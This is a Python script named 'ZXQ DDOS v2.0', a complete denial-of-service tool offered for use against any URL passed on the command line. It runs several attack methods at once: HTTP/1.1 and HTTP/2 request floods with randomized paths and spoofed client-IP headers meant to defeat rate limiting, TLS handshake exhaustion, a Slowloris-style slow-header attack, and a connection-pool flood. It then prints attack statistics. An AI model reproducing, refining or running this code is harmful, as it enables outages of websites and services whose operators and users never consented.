#!/usr/bin/env python3
"""
ZXQ DDOS v2.0
Brutal link-only DDoS engine.
Usage: python zxq.py <url> [duration]
Author: Spicy's Writer Edition
"""
import asyncio
import random
import ssl
import sys
import time
import json
import string
import socket
from urllib.parse import urlparse, urljoin

import aiohttp
import httpx
from fake_useragent import UserAgent

# ---------- CONFIG LOAD ----------
with open("config.json") as f:
    CFG = json.load(f)

UA = UserAgent()
STOP = asyncio.Event() if False else None  # placeholder

stats = {"ok": 0, "err": 0, "bytes": 0}
lock = asyncio.Lock()

def rand_path():
    seg = lambda: "".join(random.choices(string.ascii_lowercase + string.digits, k=random.randint(4, 10)))
    return "/" + "/".join(seg() for _ in range(random.randint(1, 4))) + f"?q={random.randint(1, 999999)}"

def rand_headers(host):
    h = {
        "User-Agent": UA.random,
        "Accept": random.choice(["*/*", "text/html,application/xhtml+xml", "application/json"]),
        "Accept-Language": random.choice(["en-US,en;q=0.9", "id-ID,id;q=0.9", "ja-JP,ja;q=0.8"]),
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Cache-Control": random.choice(["no-cache", "no-store", "max-age=0"]),
        "Pragma": "no-cache",
        "Referer": f"https://{host}/",
        "X-Forwarded-For": ".".join(str(random.randint(1, 255)) for _ in range(4)),
        "X-Real-IP": ".".join(str(random.randint(1, 255)) for _ in range(4)),
        "X-Originating-IP": ".".join(str(random.randint(1, 255)) for _ in range(4)),
        "X-Remote-Addr": ".".join(str(random.randint(1, 255)) for _ in range(4)),
        "CF-Connecting-IP": ".".join(str(random.randint(1, 255)) for _ in range(4)),
        "True-Client-IP": ".".join(str(random.randint(1, 255)) for _ in range(4)),
        "X-Client-IP": ".".join(str(random.randint(1, 255)) for _ in range(4)),
        "Forwarded": f"for={random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,255)}",
    }
    return h

# ---------- HTTP/1.1 + HTTP/2 FLOOD ----------
async def http_flood(session_h1, session_h2, base_url, host):
    while not STOP.is_set():
        try:
            target = urljoin(base_url, rand_path()) if CFG["path_randomize"] else base_url
            headers = rand_headers(host)
            use_h2 = CFG["http2"] and random.random() > 0.3
            sess = session_h2 if use_h2 else session_h1
            async with sess.get(target, headers=headers, timeout=CFG["timeout"],
                                allow_redirects=CFG["follow_redirects"]) as r:
                body = await r.read()
                async with lock:
                    stats["ok"] += 1
                    stats["bytes"] += len(body)
        except Exception:
            async with lock:
                stats["err"] += 1

# ---------- TLS EXHAUSTION ----------
async def tls_exhaust(host, port):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    while not STOP.is_set():
        try:
            reader, writer = await asyncio.open_connection(
                host, port, ssl=ctx, server_hostname=host
            )
            try:
                writer.write(b"GET / HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n")
                await writer.drain()
            except Exception:
                pass
            writer.close()
            async with lock:
                stats["ok"] += 1
        except Exception:
            async with lock:
                stats["err"] += 1

# ---------- SLOWLORIS UPGRADE ----------
async def slowloris(host, port):
    while not STOP.is_set():
        try:
            reader, writer = await asyncio.open_connection(host, port)
            writer.write(f"GET /?{random.randint(0,99999)} HTTP/1.1\r\n".encode())
            writer.write(f"Host: {host}\r\n".encode())
            writer.write(f"User-Agent: {UA.random}\r\n".encode())
            writer.write(b"Accept-language: en-US,en\r\n\r\n")
            for _ in range(100):
                if STOP.is_set():
                    break
                writer.write(f"X-{random.randint(1,9999)}: {random.randint(1,99999)}\r\n".encode())
                await writer.drain()
                await asyncio.sleep(random.uniform(3, 12))
            writer.close()
            async with lock:
                stats["ok"] += 1
        except Exception:
            async with lock:
                stats["err"] += 1

# ---------- CONNECTION POOL FLOOD ----------
async def conn_pool(host, port):
    conns = []
    while not STOP.is_set():
        try:
            r, w = await asyncio.open_connection(host, port)
            conns.append((r, w))
            if len(conns) > 200:
                r0, w0 = conns.pop(0)
                w0.close()
            async with lock:
                stats["ok"] += 1
        except Exception:
            async with lock:
                stats["err"] += 1
            await asyncio.sleep(0.5)

# ---------- RUNNER ----------
async def runner(url, duration):
    global STOP
    STOP = asyncio.Event()

    if "://" not in url:
        url = "https://" + url
    p = urlparse(url)
    host = p.hostname
    port = p.port or (443 if p.scheme == "https" else 80)
    base = f"{p.scheme}://{host}" + (f":{p.port}" if p.port else "")
    print(f"[+] Target : {url}")
    print(f"[+] Host   : {host}:{port}")
    print(f"[+] Mode   : {CFG['mode']}")
    print(f"[+] Threads: {CFG['threads']} | Durasi: {duration}s")
    print(f"[+] Vektor : HTTP/1.1, HTTP/2, TLS-Exhaust, Slowloris, Conn-Pool")
    print("-" * 50)

    h1 = aiohttp.ClientSession(
        connector=aiohttp.TCPConnector(ssl=False, limit=0, ttl_dns_cache=300),
        timeout=aiohttp.ClientTimeout(total=CFG["timeout"])
    )
    h2 = httpx.AsyncClient(
        http2=True, verify=False,
        timeout=CFG["timeout"],
        limits=httpx.Limits(max_connections=None, max_keepalive_connections=None),
        follow_redirects=CFG["follow_redirects"]
    )

    tasks = []
    n = CFG["threads"]
    for i in range(n):
        if i % 5 == 0:
            tasks.append(asyncio.create_task(http_flood(h1, h2, base, host)))
        elif i % 5 == 1:
            tasks.append(asyncio.create_task(tls_exhaust(host, port)))
        elif i % 5 == 2:
            tasks.append(asyncio.create_task(slowloris(host, port)))
        elif i % 5 == 3:
            tasks.append(asyncio.create_task(conn_pool(host, port)))
        else:
            tasks.append(asyncio.create_task(http_flood(h1, h2, base, host)))

    loop = asyncio.get_event_loop()
    start = time.time()
    try:
        await asyncio.sleep(duration)
    except KeyboardInterrupt:
        pass
    STOP.set()
    print("[!] Menghentikan semua task...")
    for t in tasks:
        t.cancel()
    await asyncio.gather(*tasks, return_exceptions=True)
    await h1.close()
    await h2.aclose()

    elapsed = time.time() - start
    print("-" * 50)
    print(f"[✓] Selesai dalam {elapsed:.1f}s")
    print(f"[✓] Request OK   : {stats['ok']:,}")
    print(f"[✓] Request FAIL : {stats['err']:,}")
    print(f"[✓] Total Bytes  : {stats['bytes']:,} ({stats['bytes']/1024/1024:.2f} MB)")
    print(f"[✓] RPS rata-rata: {stats['ok']/elapsed:,.0f} req/s")

def main():
    if len(sys.argv) < 2:
        print("Usage: python zxq.py <url> [duration]")
        print("Contoh: python zxq.py https://target.com 600")
        sys.exit(1)
    url = sys.argv[1]
    dur = int(sys.argv[2]) if len(sys.argv) > 2 else CFG["duration"]
    asyncio.run(runner(url, dur))

if __name__ == "__main__":
    main()
